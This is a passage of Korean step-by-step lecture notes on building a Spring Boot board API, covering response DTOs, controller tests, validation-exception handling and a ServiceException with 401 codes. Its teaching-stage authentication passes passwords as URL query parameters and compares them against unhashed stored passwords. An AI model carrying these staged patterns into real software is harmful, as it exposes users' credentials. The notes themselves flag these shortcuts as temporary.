10          LocalDateTime modifyDate,
11          int authorId,
12          String authorName,
13          String title,
14          String content
15  ) {
16      public PostDto(Post post) {
17          this(
18                  post.getId(),
19                  post.getCreateDate(),
20                  post.getModifyDate(),
21                  post.getAuthor().getId(),
22                  post.getAuthor().getName(),
23                  post.getTitle(),
24                  post.getContent()
25          );
26      }
27  }
```

- **[11~12]** 작성자 정보로 `authorId`와 `authorName` 두 값만 추가합니다. `Member author`를 통째로 넣으면 `username`, `password`까지 JSON에 실리므로, 필요한 값만 골라 평평하게 담습니다(8강의 최소 공개 원칙).
- **[16~26]** `record`의 보조 생성자입니다. `Post`를 받아 필요한 값만 꺼내 정식 생성자(`this(...)`)에 넘깁니다. 필드 순서와 인자 순서가 같아야 합니다.
- **[21~22]** 5강에서 추가한 `post.getAuthor()`로 작성자를 꺼내 id와 이름을 읽습니다.

응답 예시(글 단건조회 `GET /api/v1/posts/1`)는 이런 모양이 됩니다.

```json
{
  "id": 1,
  "createDate": "...",
  "modifyDate": "...",
  "authorId": 3,
  "authorName": "유저1",
  "title": "제목 1",
  "content": "내용 1"
}
```

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

### 커밋 006: `PostCommentDto`에 `authorId`·`authorName`·`postId` 추가 (6강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/postComment/dto/PostCommentDto.java` | `authorId`, `authorName`, `postId` 필드 추가 |

댓글 응답에도 작성자 id·이름과, 어느 글에 달린 댓글인지(`postId`)가 함께 나갑니다.

#### 코드 상세 설명

> 줄 번호는 006 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `PostCommentDto.java`**

```java
 7  public record PostCommentDto(
 8          int id,
 9          LocalDateTime createDate,
10          LocalDateTime modifyDate,
11          int authorId,
12          String authorName,
13          int postId,
14          String content
15  ) {
16      public PostCommentDto(PostComment postComment) {
17          this(
18                  postComment.getId(),
19                  postComment.getCreateDate(),
20                  postComment.getModifyDate(),
21                  postComment.getAuthor().getId(),
22                  postComment.getAuthor().getName(),
23                  postComment.getPost().getId(),
24                  postComment.getContent()
25          );
26      }
27  }
```

- **[11~12, 21~22]** 커밋 005의 `PostDto`와 같은 방식으로 작성자의 id와 이름만 담습니다.
- **[13, 23]** `postId`: 댓글이 속한 글의 번호입니다. 여기서도 `Post` 객체 전체가 아니라 id 하나만 넣습니다. 글 전체를 넣으면 글의 제목·내용, 글 작성자 정보까지 딸려 나갑니다(8강에서 이런 "과한 DTO" 예시를 봅니다).

응답 예시(4번 댓글, 8강 노트의 "적당한 DTO 결과"와 같은 모양)입니다.

```json
{
  "id": 4,
  "createDate": "...",
  "modifyDate": "...",
  "authorId": 5,
  "authorName": "유저3",
  "postId": 2,
  "content": "댓글 2-1"
}
```

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 7강: 바뀐 DTO 스펙을 테스트에 반영

6강에서 글·댓글 DTO에 `authorId`, `authorName`, `postId`를 추가했습니다. 응답 스펙이 바뀌었으면 테스트도 그 스펙을 확인해야 합니다. 필드가 늘었다고 기존 테스트가 깨지지는 않지만(없는 필드를 검사하지 않을 뿐), 그대로 두면 새 필드가 잘못 나가도 테스트가 알아채지 못합니다. 7강은 글·댓글 컨트롤러 테스트에 새 필드 검사를 추가하는 커밋 하나입니다.

### 커밋 007: 글/댓글 테스트에 `authorId`·`authorName`·`postId` 검사 추가 (7강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성·단건조회·다건조회 테스트에 `authorId`, `authorName` 검사 추가 |
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | 댓글 단건조회·다건조회·작성 테스트에 `authorId`, `authorName`, `postId` 검사 추가 |

메인 코드는 그대로이고 테스트만 늘었습니다. 6강에서 바꾼 DTO 스펙을 테스트가 확인합니다.

#### 코드 상세 설명

> 줄 번호는 007 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`**

```java
50          Post post = postService.findLatest().get();
51
52          resultActions
...
58                  .andExpect(jsonPath("$.data.id").value(post.getId()))
...
61                  .andExpect(jsonPath("$.data.authorId").value(post.getAuthor().getId()))
62                  .andExpect(jsonPath("$.data.authorName").value(post.getAuthor().getName()))
63                  .andExpect(jsonPath("$.data.title").value("제목"))
```

```java
205          Post post = postService.findById(id).get();
...
214                  .andExpect(jsonPath("$.authorId").value(post.getAuthor().getId()))
215                  .andExpect(jsonPath("$.authorName").value(post.getAuthor().getName()))
```

```java
257          for (int i = 0; i < posts.size(); i++) {
258              Post post = posts.get(i);
...
263                      .andExpect(jsonPath("$[%d].authorId".formatted(i)).value(post.getAuthor().getId()))
264                      .andExpect(jsonPath("$[%d].authorName".formatted(i)).value(post.getAuthor().getName()))
```

- **[61~62]** 글 작성(`t1`) 테스트입니다. 작성 응답은 `RsData`로 감싸져 있으므로 경로가 `$.data.authorId`입니다. 기대값은 하드코딩하지 않고, **[50]** 에서 DB에서 꺼낸 방금 쓴 글의 작성자(`post.getAuthor()`)에서 가져옵니다. 지금은 컨트롤러가 작성자를 user1로 고정하므로 user1의 값과 비교하게 됩니다.
- **[214~215]** 글 단건조회(`t4`) 테스트입니다. 조회 응답은 `RsData` 없이 `PostDto`가 바로 나가므로 경로가 `$.authorId`입니다.
- **[263~264]** 글 다건조회(`t5`) 테스트입니다. 응답 배열의 `i`번째 항목(`$[i]`)과 DB의 `i`번째 글을 하나씩 비교합니다.
- `jsonPath(...)`는 응답 JSON에서 해당 경로의 값을 꺼내고, `.value(...)`는 그 값이 기대값과 같은지 확인합니다.

**② `ApiV1PostCommentControllerTest.java`**

```java
46          Post post = postService.findById(postId).get();
47          PostComment postComment = post.findCommentById(id).get();
...
56                  .andExpect(jsonPath("$.authorId").value(postComment.getAuthor().getId()))
57                  .andExpect(jsonPath("$.authorName").value(postComment.getAuthor().getName()))
58                  .andExpect(jsonPath("$.postId").value(postComment.getPost().getId()))
```

```java
89                      .andExpect(jsonPath("$[%d].authorId".formatted(i)).value(postComment.getAuthor().getId()))
90                      .andExpect(jsonPath("$[%d].authorName".formatted(i)).value(postComment.getAuthor().getName()))
91                      .andExpect(jsonPath("$[%d].postId".formatted(i)).value(postComment.getPost().getId()))
```

```java
159          Post post = postService.findById(postId).get();
160          PostComment postComment = post.getComments().getLast();
...
171                  .andExpect(jsonPath("$.data.authorId").value(postComment.getAuthor().getId()))
172                  .andExpect(jsonPath("$.data.authorName").value(postComment.getAuthor().getName()))
173                  .andExpect(jsonPath("$.data.postId").value(postComment.getPost().getId()))
```

- **[56~58]** 댓글 단건조회(`t1`): 작성자 id·이름과 `postId`가 DB의 댓글과 같은지 확인합니다.
- **[89~91]** 댓글 다건조회(`t2`): 1번 글의 댓글 목록을 순서대로 비교합니다. 5강 샘플 데이터에서 1번 글의 댓글은 user1, user1, user2가 썼으므로 작성자가 서로 다른 항목도 검사하게 됩니다.
- **[171~173]** 댓글 작성(`t5`): **[160]** 에서 방금 단 댓글(목록의 마지막)을 꺼내 응답과 비교합니다. 응답이 `RsData`이므로 `$.data.` 아래를 봅니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 8강: DTO에는 꼭 필요한 데이터만 (커밋 없음)

6강에서 DTO에 `author` 객체 대신 `authorId`, `authorName`만 넣은 이유를 설명하는 강입니다. 원칙은 **최소 공개 원칙**: 응답에는 클라이언트에게 꼭 필요한 데이터만 담습니다.

4번 댓글을 예로 들면, 적당한 DTO는 이렇습니다.

```json
{
  "id": 4,
  "createDate": "2025-07-03T12:27:54.653847",
  "modifyDate": "2025-07-03T12:27:54.653847",
  "authorId": 5,
  "authorName": "유저3",
  "postId": 2,
  "content": "댓글 2-1"
}
```

반면 엔티티 관계를 그대로 따라가면 `author`에는 작성자의 모든 정보가, `post`에는 글 전체와 그 글의 작성자 정보까지 중첩되어 나갑니다. 댓글 하나를 보여 주는 데 필요 없는 데이터가 대부분이고, 엔티티에 필드가 늘수록(예: 회원의 `username`, `password`) 의도하지 않은 정보까지 노출될 위험이 커집니다. 그래서 연관된 엔티티는 **id와 화면에 필요한 값 몇 개만 평평하게** 꺼내 담고, 더 필요하면 클라이언트가 그 id로 따로 조회하게 합니다.

## 9강: 글 작성 시 username을 받아 작성자로 사용

5강부터 API로 쓴 글은 누가 보내든 작성자가 user1이었습니다. 9강에서는 처음으로 **요청자가 자기가 누구인지 스프링부트에게 알려 주는** 방법을 씁니다. 가장 단순한 방법으로, 글 작성 요청에 `username` 파라미터를 붙이게 하고 그 회원을 작성자로 삼습니다. 4강의 비유로 말하면 `username`이 일종의 신분증 역할을 합니다.

9강은 두 커밋으로 나뉩니다. 먼저 `username` 파라미터를 받고 검증 규칙을 붙이고(008), 그 검증이 실패했을 때 나오는 `ConstraintViolationException`을 다른 검증 오류와 같은 형식(`400-1`)으로 응답하게 합니다(009).

다만 이 방식에는 큰 문제가 있습니다. **사칭이 가능합니다.** user2가 `username=user1`을 보내면 user1인 척 글을 쓸 수 있습니다. 이 문제는 10강에서 막습니다.

### 커밋 008: 글 작성 시 `username` 파라미터로 작성자 지정 (9강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 클래스에 `@Validated` 추가, `write`가 `username` 파라미터를 받아 그 회원을 작성자로 사용 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성 테스트 요청에 `?username=user1` 추가 |

이제 글 작성 요청에 `username`을 보내야 하고, 그 회원이 작성자가 됩니다. 댓글 작성은 아직 user1 고정 그대로입니다.

#### 코드 상세 설명

> 줄 번호는 008 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
21  @RestController
22  @Validated
23  @RequestMapping("/api/v1/posts")
...
78      @PostMapping
79      @Transactional
80      @Operation(summary = "작성")
81      public RsData<PostDto> write(
82              @RequestBody @Valid PostWriteReqBody reqBody,
83              @NotBlank @Size(min = 2, max = 30) String username
84      ) {
85          Member actor = memberService.findByUsername(username).get();
86          Post post = postService.write(actor, reqBody.title, reqBody.content);
```

- **[83]** `String username`: 어노테이션 없이 단순 타입(String)을 파라미터로 두면 스프링은 이를 **요청 파라미터**(`@RequestParam`)로 해석합니다. 그래서 `POST /api/v1/posts?username=user1`의 `user1`이 여기로 들어옵니다. 본문(JSON)은 그대로 `reqBody`로 받습니다.
- **[83]** `@NotBlank @Size(min = 2, max = 30)`: 비어 있거나 길이가 2~30자를 벗어나면 안 된다는 검증 규칙입니다.
- **[22]** `@Validated`: **[83]** 처럼 메서드 파라미터에 직접 붙인 검증 어노테이션은 클래스에 `@Validated`가 있어야 동작합니다. 스프링이 이 컨트롤러를 프록시로 감싸 메서드 호출 전에 파라미터를 검사하고, 규칙을 어기면 `ConstraintViolationException`을 던집니다.
  - 요청 본문 객체(`reqBody`)는 기존처럼 `@Valid`로 검증되고, 실패하면 `MethodArgumentNotValidException`이 납니다. 예외 종류가 다르므로 처리도 따로 필요합니다(커밋 009).
- **[85]** 5강의 `findByUsername("user1")` 대신 받은 `username`으로 회원을 찾습니다. 없는 username이면 `.get()`에서 `NoSuchElementException`이 나고, 기존 `GlobalExceptionHandler`가 `404-1`("해당 데이터가 존재하지 않습니다.")로 응답합니다.

**② `ApiV1PostControllerTest.java`**

```java
36      void t1() throws Exception {
37          ResultActions resultActions = mvc
38                  .perform(
39                          post("/api/v1/posts?username=user1")
```

- **[39]** 글 작성 테스트에 `username=user1`을 붙였습니다. 이제 이 파라미터가 없으면 검증에 걸리므로 테스트 요청도 스펙에 맞춰야 합니다. 작성자 검사(`authorId`, `authorName`)는 7강에서 이미 DB의 글 작성자와 비교하도록 해 두었으므로 그대로 둡니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 정상 | `POST /api/v1/posts?username=user1` + 제목/내용 | `201-1`, 작성자 user1 |
| 다른 회원으로 | `POST /api/v1/posts?username=user2` + 제목/내용 | `201-1`, 작성자 user2 (사칭 가능) |
| 없는 회원 | `POST /api/v1/posts?username=nobody` | `404-1` 해당 데이터가 존재하지 않습니다. |

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

### 커밋 009: `ConstraintViolationException`을 `400-1`로 응답 (9강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java` | `ConstraintViolationException` 처리 메서드 추가 |

커밋 008에서 `username` 파라미터에 검증을 붙였지만, 검증에 실패하면 나는 `ConstraintViolationException`을 처리하는 곳이 없었습니다. 이 커밋으로 그 경우도 요청 본문 검증 실패(`MethodArgumentNotValidException`)와 같은 모양, 즉 `400` 상태에 `resultCode` `400-1`과 `필드명-규칙-메시지` 형식의 `msg`로 응답합니다.

#### 코드 상세 설명

> 줄 번호는 009 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `GlobalExceptionHandler.java`**

```java
34      @ExceptionHandler(ConstraintViolationException.class)
35      public ResponseEntity<RsData<Void>> handle(ConstraintViolationException ex) {
36          String message = ex.getConstraintViolations()
37                  .stream()
38                  .map(violation -> {
39                      String field = violation.getPropertyPath().toString().split("\\.", 2)[1];
40                      String[] messageTemplateBits = violation.getMessageTemplate()
41                              .split("\\.");
42                      String code = messageTemplateBits[messageTemplateBits.length - 2];
43                      String _message = violation.getMessage();
44
45                      return "%s-%s-%s".formatted(field, code, _message);
46                  })
47                  .sorted(Comparator.comparing(String::toString))
48                  .collect(Collectors.joining("\n"));
49
50          return new ResponseEntity<>(
51                  new RsData<>(
52                          "400-1",
53                          message
54                  ),
55                  BAD_REQUEST
56          );
57      }
...
59      @ExceptionHandler(MethodArgumentNotValidException.class)
60      public ResponseEntity<RsData<Void>> handle(MethodArgumentNotValidException ex) {
...
66                  .map(error -> error.getField() + "-" + error.getCode() + "-" + error.getDefaultMessage())
```

- **[34]** `@ExceptionHandler(ConstraintViolationException.class)`: 컨트롤러에서 이 예외가 밖으로 나오면 이 메서드가 대신 응답을 만듭니다. 메서드 이름은 다른 핸들러처럼 `handle`로 같고, 파라미터 타입으로 구분됩니다(오버로딩).
- **[36~37]** 한 요청에서 여러 규칙이 동시에 어긋날 수 있으므로, 위반 목록(`getConstraintViolations()`)을 하나씩 문자열로 바꿉니다.
- **[39]** 필드 이름 구하기: 메서드 파라미터 검증의 경로(`getPropertyPath()`)는 `메서드명.파라미터명` 모양(예: `write.username`)입니다. 첫 번째 `.`에서 둘로 나눠 뒤쪽(`username`)만 씁니다.
- **[40~42]** 규칙 이름 구하기: 메시지 템플릿은 `{jakarta.validation.constraints.NotBlank.message}` 같은 모양입니다. `.`으로 쪼갠 뒤 끝에서 두 번째 조각을 꺼내면 `NotBlank`, `Size` 같은 규칙 이름이 됩니다.
- **[43]** 실제 오류 메시지(템플릿이 번역된 문장)입니다.
- **[45]** `username-NotBlank-<메시지>` 형식으로 합칩니다. **[66]** 의 `MethodArgumentNotValidException` 처리(`필드-코드-메시지`)와 같은 형식이라, 클라이언트는 본문 검증이든 파라미터 검증이든 같은 방식으로 오류를 읽을 수 있습니다.
- **[47~48]** 정렬한 뒤 줄바꿈으로 이어 붙입니다. 위반 순서가 매번 달라질 수 있으므로 정렬해서 결과를 일정하게 만듭니다.
- **[50~56]** HTTP 상태 `400 Bad Request`, `resultCode` `400-1`로 응답합니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| username 없음 | `POST /api/v1/posts` + 제목/내용 | `400`, `400-1`, `username-NotBlank-...` |
| username 너무 짧음 | `POST /api/v1/posts?username=a` + 제목/내용 | `400`, `400-1`, `username-Size-...` |

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 10강: 비밀번호까지 받아서 사칭 막기

9강 방식은 `username`만 알면 누구든 그 회원인 척할 수 있었습니다. 10강에서는 글 작성 요청에 `password`도 받아서, 그 회원의 비밀번호와 일치할 때만 작성자로 인정합니다. 남의 비밀번호까지 알아야 하므로 사칭이 쉽지 않습니다. 커밋은 하나입니다.

하지만 아직 남은 문제가 있습니다.

- **오류 응답이 통일되지 않습니다.** username이 틀리면 `404-1` 응답이 오고, password가 틀리면 처리되지 않은 예외로 전혀 다른 모양의 오류가 옵니다. 이건 11강에서 고칩니다.
- 매 요청마다 username과 password를 함께 보내야 합니다.
- 그러려면 클라이언트(스마트폰, 웹브라우저)가 username과 password를 저장하고 있어야 합니다.

### 커밋 010: 글 작성 시 `password`도 받아 비밀번호 확인 (10강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `write`가 `password` 파라미터도 받고, 회원의 비밀번호와 다르면 예외를 던짐 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성 테스트 요청에 `&password=1234` 추가 |

username과 password가 모두 맞아야 글을 쓸 수 있습니다. 9강의 사칭 문제가 막힙니다.

#### 코드 상세 설명

> 줄 번호는 010 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
81      public RsData<PostDto> write(
82              @RequestBody @Valid PostWriteReqBody reqBody,
83              @NotBlank @Size(min = 2, max = 30) String username,
84              @NotBlank @Size(min = 2, max = 30) String password
85      ) {
86          Member actor = memberService.findByUsername(username).get();
87          if (!actor.getPassword().equals(password)) throw new IllegalArgumentException("비밀번호가 일치하지 않습니다.");
88
89          Post post = postService.write(actor, reqBody.title, reqBody.content);
```

- **[84]** `username`과 같은 방식으로 `password`도 요청 파라미터로 받고 같은 검증 규칙을 붙입니다. 규칙을 어기면 9강에서 만든 `ConstraintViolationException` 처리로 `400-1` 응답이 나갑니다.
- **[87]** 찾은 회원의 비밀번호(`getPassword()`, `Member`의 `@Getter`가 만든 메서드)와 받은 `password`를 비교합니다. 문자열 비교는 `==`가 아니라 `equals`로 합니다. 4강에서 본 것처럼 비밀번호는 암호화 없이 저장돼 있으므로 그대로 비교할 수 있습니다.
  - 다르면 `IllegalArgumentException`을 던집니다. 그런데 `GlobalExceptionHandler`에는 이 예외를 처리하는 메서드가 없어서, 우리가 정한 `RsData` 형식이 아닌 응답이 나갑니다. username이 틀린 경우(**[86]** 의 `.get()` → `NoSuchElementException` → `404-1`)와 응답 모양이 달라지는 것이 노트에서 말한 "오류 메시지가 통일되지 않는" 문제입니다.

**② `ApiV1PostControllerTest.java`**

```java
39                          post("/api/v1/posts?username=user1&password=1234")
```

- **[39]** 4강의 샘플 회원 비밀번호가 `1234`이므로 그 값을 함께 보냅니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 정상 | `POST /api/v1/posts?username=user1&password=1234` | `201-1`, 작성자 user1 |
| 비밀번호 틀림 | `POST /api/v1/posts?username=user1&password=9999` | `IllegalArgumentException`이 처리되지 않아 `RsData`가 아닌 오류 응답 |
| 없는 회원 | `POST /api/v1/posts?username=nobody&password=1234` | `404-1` 해당 데이터가 존재하지 않습니다. |

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 11강: 오류 응답 통일, `ServiceException` 도입

10강에서 사칭은 막았지만, username이 틀릴 때(`404-1`)와 password가 틀릴 때(처리되지 않은 `IllegalArgumentException`)의 오류 응답 모양이 서로 달랐습니다. 11강에서는 `resultCode`와 `msg`를 함께 담을 수 있는 예외 `ServiceException`을 만들어, 서비스 규칙을 어긴 경우를 모두 이 예외로 던지고 `RsData` 형식으로 응답하게 합니다.

세 커밋으로 나뉩니다.

- 커밋 011: `ServiceException`을 만들고 글 작성의 두 실패 경우(`401-1`, `401-2`)를 이 예외로 바꿉니다.
- 커밋 012: `GlobalExceptionHandler`가 `ServiceException`을 받아 `RsData`로 응답합니다(상태 코드는 일단 400).
- 커밋 013: `HttpServletResponse`로 상태 코드를 `resultCode`에 맞게(401) 직접 설정합니다.

남은 문제는 두 가지입니다. 매 요청마다 username/password를 보내야 하고, 그러려면 클라이언트에 username/password가 저장돼 있어야 합니다.

### 커밋 011: `ServiceException` 추가, 글 작성 인증 실패에 적용 (11강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/exception/ServiceException.java` | 새 파일. `resultCode`와 `msg`를 담는 런타임 예외 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 없는 회원은 `401-1`, 비밀번호 불일치는 `401-2`인 `ServiceException`을 던짐 |

두 실패 경우가 같은 예외 타입, 같은 정보(`resultCode` + `msg`)로 정리됩니다. 다만 이 커밋에서는 아직 `ServiceException`을 처리하는 핸들러가 없으므로, 응답 모양은 다음 커밋에서 맞춥니다.

#### 코드 상세 설명

> 줄 번호는 011 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ServiceException.java`**

```java
 5  public class ServiceException extends RuntimeException {
 6      private final String resultCode;
 7      private final String msg;
 8
 9      public ServiceException(String resultCode, String msg) {
10          super(resultCode + " : " + msg);
11          this.resultCode = resultCode;
12          this.msg = msg;
13      }
14
15      public RsData<Void> getRsData() {
16          return new RsData<>(resultCode, msg, null);
17      }
18  }
```

- **[5]** `RuntimeException`을 상속하므로 언체크 예외입니다. 메서드에 `throws`를 적지 않아도 어디서든 던질 수 있습니다.
- **[6~7]** 기존 예외(`IllegalArgumentException` 등)는 메시지 하나만 담을 수 있지만, 우리 API 응답(`RsData`)에는 `resultCode`와 `msg`가 둘 다 필요합니다. 그래서 두 값을 모두 담는 예외를 직접 만듭니다.
- **[10]** 부모 생성자에도 `"401-2 : 비밀번호가 일치하지 않습니다."` 같은 메시지를 넘겨, 로그나 스택 트레이스에서 어떤 오류인지 바로 보이게 합니다.
- **[15~17]** 예외가 가진 정보를 그대로 `RsData`로 바꿔 줍니다. 예외 핸들러가 이 메서드 하나로 응답 본문을 만들 수 있습니다(커밋 012). 오류 응답이라 `data`는 `null`입니다.

**② `ApiV1PostController.java`**

```java
87          Member actor = memberService.findByUsername(username).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 회원입니다."));
88          if (!actor.getPassword().equals(password)) throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");
```

- **[87]** `Optional.get()` 대신 `orElseThrow(...)`를 씁니다. 값이 없을 때 `NoSuchElementException`(→ `404-1` "해당 데이터가 존재하지 않습니다.") 대신 우리가 정한 예외를 던집니다. 회원이 없는 건 "글이 없다(404)"가 아니라 "신원 확인 실패"이므로 `401-1`로 구분합니다.
- **[88]** 10강의 `IllegalArgumentException`을 `ServiceException("401-2", ...)`로 바꿉니다. 둘 다 `401`(인증 실패) 계열이고 뒤 번호로 원인을 구분합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

### 커밋 012: `GlobalExceptionHandler`에 `ServiceException` 처리 추가 (11강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java` | `ServiceException`을 받아 `RsData` 본문으로 응답하는 메서드 추가 |

이제 username이 틀려도, password가 틀려도 같은 `RsData` 모양(`resultCode` + `msg`)으로 응답합니다. 다만 HTTP 상태 코드는 모두 `400`으로 고정이라, 본문의 `resultCode`(`401-1`, `401-2`)와 맞지 않습니다. 이건 다음 커밋에서 고칩니다.

#### 코드 상세 설명

> 줄 번호는 012 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `GlobalExceptionHandler.java`**

```java
91      @ExceptionHandler(ServiceException.class)
92      public ResponseEntity<RsData<Void>> handle(ServiceException ex) {
93          return new ResponseEntity<>(
94                  ex.getRsData(),
95                  BAD_REQUEST
96          );
97      }
```

- **[91]** 컨트롤러(또는 그 안에서 부른 서비스)에서 `ServiceException`이 나오면 이 메서드가 응답을 만듭니다. 앞으로 다른 기능에서도 `ServiceException`만 던지면 같은 형식으로 응답하게 됩니다.
- **[94]** 커밋 011에서 만든 `getRsData()`로 응답 본문을 만듭니다. 예외에 담긴 `resultCode`와 `msg`가 그대로 JSON이 됩니다.
- **[95]** 상태 코드는 다른 핸들러들처럼 `ResponseEntity`에 직접 넣는데, 여기서는 `BAD_REQUEST`(400)로 고정했습니다. 그래서 본문은 `401-2`인데 상태는 `400`인 어긋남이 생깁니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 없는 회원 | `POST /api/v1/posts?username=nobody&password=1234` | 상태 `400`, `401-1` 존재하지 않는 회원입니다. |
| 비밀번호 틀림 | `POST /api/v1/posts?username=user1&password=9999` | 상태 `400`, `401-2` 비밀번호가 일치하지 않습니다. |

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

### 커밋 013: `ServiceException` 응답 상태 코드를 `resultCode`에 맞춤 (11강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java` | `@ControllerAdvice` → `@RestControllerAdvice`, `ServiceException` 핸들러가 `HttpServletResponse`로 상태 코드를 직접 설정하고 `RsData`를 바로 반환 |

이제 `401-1`, `401-2` 응답의 HTTP 상태 코드도 `401`입니다. 본문의 `resultCode`와 실제 상태 코드가 일치합니다.

#### 코드 상세 설명

> 줄 번호는 013 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `GlobalExceptionHandler.java`**

```java
22  @RestControllerAdvice
23  @RequiredArgsConstructor
24  public class GlobalExceptionHandler {
...
92      @ExceptionHandler(ServiceException.class)
93      public RsData<Void> handle(ServiceException ex, HttpServletResponse response) {
94          RsData<Void> rsData = ex.getRsData();
95
96          response.setStatus(rsData.statusCode());
97
98          return rsData;
99      }
```

- **[22]** `@RestControllerAdvice`는 `@ControllerAdvice`에 `@ResponseBody`가 더해진 것입니다. 지금까지 핸들러들은 `ResponseEntity`를 돌려줬기 때문에 `@ControllerAdvice`로도 본문이 JSON으로 나갔습니다. 하지만 **[93]** 처럼 `RsData`를 그대로 반환하려면 "반환값을 응답 본문(JSON)으로 쓰라"는 `@ResponseBody`가 필요합니다. 기존 `ResponseEntity` 핸들러들은 바꾸지 않아도 그대로 동작합니다.
- **[93]** 핸들러 메서드 파라미터에 `HttpServletResponse`를 적으면 스프링이 현재 요청의 응답 객체를 넣어 줍니다. 이걸로 상태 코드를 직접 바꿀 수 있습니다.
- **[96]** `RsData`의 `statusCode`는 생성자에서 `resultCode`의 앞부분(`"401-2"` → `401`)을 숫자로 바꿔 둔 값입니다. 이 값을 응답 상태로 설정하므로 `resultCode`가 무엇이든 상태 코드가 자동으로 맞춰집니다. `statusCode`는 `@JsonIgnore`라 JSON 본문에는 나가지 않습니다.
  - 컨트롤러 메서드의 상태 코드는 `ResponseAspect`가 같은 방식(`response.setStatus(rsData.statusCode())`)으로 맞추고 있습니다. 하지만 그 AOP는 컨트롤러의 매핑 메서드(`@GetMapping` 등)에만 걸리므로, 예외 핸들러에서는 이렇게 직접 설정합니다.
- **[98]** 본문은 예외의 `RsData` 그대로입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 정상 | `POST /api/v1/posts?username=user1&password=1234` | 상태 `201`, `201-1` |
| 없는 회원 | `POST /api/v1/posts?username=nobody&password=1234` | 상태 `401`, `401-1` 존재하지 않는 회원입니다. |
| 비밀번호 틀림 | `POST /api/v1/posts?username=user1&password=9999` | 상태 `401`, `401-2` 비밀번호가 일치하지 않습니다. |

**테스트 결과**: `./gradlew test` 전체 통과 (14개)

## 12강: `ServiceException`을 만든 이유 (커밋 없음)

- 11강 전에는 비밀번호가 틀리면 `IllegalArgumentException("비밀번호가 일치하지 않습니다.")`를 던졌습니다. 자바 기본 예외는 **메시지 하나**만 담을 수 있어서, 응답에 넣을 `resultCode`(`401-2` 같은 값)를 함께 실어 보낼 방법이 없습니다.
- `ServiceException`은 `resultCode`와 `msg`를 **둘 다** 필드로 가집니다. `getRsData()`로 곧바로 `RsData`를 만들 수 있으므로, 예외를 던진 곳에서 정한 코드와 메시지가 그대로 응답 JSON이 됩니다.
- `GlobalExceptionHandler`는 이 `RsData`의 `statusCode`(`resultCode`의 `-` 앞 숫자)로 HTTP 상태 코드를 정합니다(011-3). 그래서 `401-1`(없는 회원)과 `401-2`(비밀번호 불일치)처럼 같은 401이면서도 원인을 구분해서 알려 줄 수 있습니다.

## 13강: 지금까지 총정리 (커밋 없음)

11강까지 사칭 문제와 오류 메시지 문제를 해결했습니다. 이 강에서는 남은 문제를 정리하고, 다음 방향(API KEY)을 정합니다.

- **서버는 기억력이 없습니다.** 스프링부트 서버는 이전 요청을 기억하지 못하므로, 어떤 요청이 user1이 보낸 것인지 user2가 보낸 것인지 스스로 알 수 없습니다.
- 그래서 **모든 요청에 "보낸 사람이 누구인지"에 대한 정보**가 들어 있어야 합니다. 이것을 **인증정보(신분증)** 라고 부릅니다. 지금까지는 `username`/`password`가 그 역할을 했습니다(글 작성 시 `?username=...&password=...`).
- 사용자에게 글을 쓸 때마다 아이디와 비밀번호를 입력하라고 할 수는 없습니다. 따라서 로그인에 성공하면 사용자를 구분할 정보를 **클라이언트(앱, 브라우저)에 저장**해 두고, 이후 글 목록 조회·글 수정·글 삭제·댓글 삭제 같은 API를 부를 때마다 자동으로 포함시켜야 합니다.
- 그런데 그 정보가 `username`/`password`라면 보안상 두 가지 문제가 있습니다.
